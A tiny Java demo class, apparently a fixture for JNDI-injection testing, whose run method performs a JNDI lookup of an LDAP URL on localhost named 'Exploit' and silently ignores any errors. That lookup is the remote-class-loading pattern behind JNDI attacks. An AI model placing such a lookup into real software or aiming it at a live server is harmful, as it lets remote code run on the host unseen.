package demo;

import javax.naming.Context;

public class JndiLookupRunnable implements Runnable {
    private final Context context;

    public JndiLookupRunnable(Context context) {
        this.context = context;
    }

    @Override
    public void run() {
        doLookup();
    }

    private void doLookup() {
        try {
            context.lookup("ldap://127.0.0.1:1389/Exploit");
        } catch (Exception ignored) {
        }
    }
}
